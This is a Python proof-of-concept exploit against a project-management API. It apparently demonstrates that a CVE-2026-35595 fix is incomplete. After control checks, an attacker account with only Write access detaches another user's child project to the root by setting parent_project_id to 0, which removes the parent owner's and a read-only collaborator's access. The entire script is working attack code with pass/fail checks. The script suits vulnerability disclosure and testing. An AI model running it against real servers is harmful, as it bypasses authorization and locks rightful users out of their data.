import json, sys, secrets, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/")
API = BASE + "/api/v1"
SUF = secrets.token_hex(4)

def req(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(API + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None), resp.headers
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            j = json.loads(raw)
        except Exception:
            j = raw.decode(errors="replace")
        return e.code, j, e.headers

def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)

def user(name):
    u = f"{name}{SUF}"
    pw = "Passw0rd!" + SUF
    st, b, _ = req("POST", "/register", body={"username": u, "password": pw, "email": f"{u}@example.com"})
    if st != 200:
        fail(f"register {u}: {st} {b}")
    st, b, _ = req("POST", "/login", body={"username": u, "password": pw})
    if st != 200:
        fail(f"login {u}: {st} {b}")
    return u, b["token"]

alice, ta = user("alice")      # owner of the shared parent project
carol, tc = user("carol")      # collaborator (Write) who owns a child project
bob, tb = user("bob")          # read-only collaborator
mallory, tm = user("mallory")  # attacker: only Write on the parent

st, P, _ = req("PUT", "/projects", ta, {"title": "Team Workspace"})
if st not in (200, 201): fail(f"create P {st} {P}")
pid = P["id"]
for u, perm in ((carol, 1), (mallory, 1), (bob, 0)):
    st, b, _ = req("PUT", f"/projects/{pid}/users", ta, {"username": u, "permission": perm})
    if st not in (200, 201): fail(f"share P with {u}: {st} {b}")

st, C, _ = req("PUT", "/projects", tc, {"title": "Secret Child", "parent_project_id": pid})
if st not in (200, 201): fail(f"create C {st} {C}")
cid = C["id"]
st, M, _ = req("PUT", "/projects", tm, {"title": "Mallory Root"})
if st not in (200, 201): fail(f"create mallory root {st} {M}")
mid = M["id"]

# ---- controls: the permission rules hold ----
st, b, h = req("GET", f"/projects/{cid}", tm)
print("mallory GET child:", st, "x-max-permission =", h.get("x-max-permission"))
if st != 200 or h.get("x-max-permission") != "1": fail("mallory should have exactly Write on child")
st, b, h = req("GET", f"/projects/{cid}", ta)
print("alice (owner of parent) GET child:", st, "x-max-permission =", h.get("x-max-permission"))
if st != 200 or h.get("x-max-permission") != "2": fail("alice should be Admin on child")
st, b, _ = req("GET", f"/projects/{cid}", tb)
print("bob GET child:", st)
if st != 200: fail("bob should read child")

st, b, _ = req("DELETE", f"/projects/{cid}", tm)
print("CONTROL mallory DELETE child (needs Admin):", st)
if st != 403: fail("control: delete should be forbidden")
st, b, _ = req("DELETE", f"/projects/{pid}/users/{bob}", tm)
print("CONTROL mallory remove bob's share (needs Admin):", st)
if st != 403: fail("control: share removal should be forbidden")
st, b, _ = req("POST", f"/projects/{cid}", tm, {"title": "Secret Child", "parent_project_id": mid})
print("CONTROL mallory reparent child under own root (CVE-2026-35595 fix):", st)
if st != 403: fail("control: reparent should be forbidden by the fix")

# ---- gap: detach-to-root with only Write ----
st, b, _ = req("POST", f"/projects/{cid}", tm, {"title": "Secret Child", "parent_project_id": 0})
print("GAP mallory detach child to root (parent_project_id=0):", st)
if st != 200: fail(f"detach rejected: {st} {b}")

st, b, _ = req("GET", f"/projects/{cid}", tc)
print("carol sees child parent_project_id =", b.get("parent_project_id") if isinstance(b, dict) else b)
if st != 200 or b.get("parent_project_id") != 0: fail("child not detached")
st_a, _, _ = req("GET", f"/projects/{cid}", ta)
st_b, _, _ = req("GET", f"/projects/{cid}", tb)
print("after detach: alice GET child:", st_a, "| bob GET child:", st_b)
if st_a == 200 or st_b == 200: fail("access was not removed")
st, b, _ = req("GET", f"/projects/{pid}/users", ta)
print("bob's share on parent still exists:", any(x.get("username") == bob for x in (b or [])))

print("PROOF: OK")
sys.exit(0)
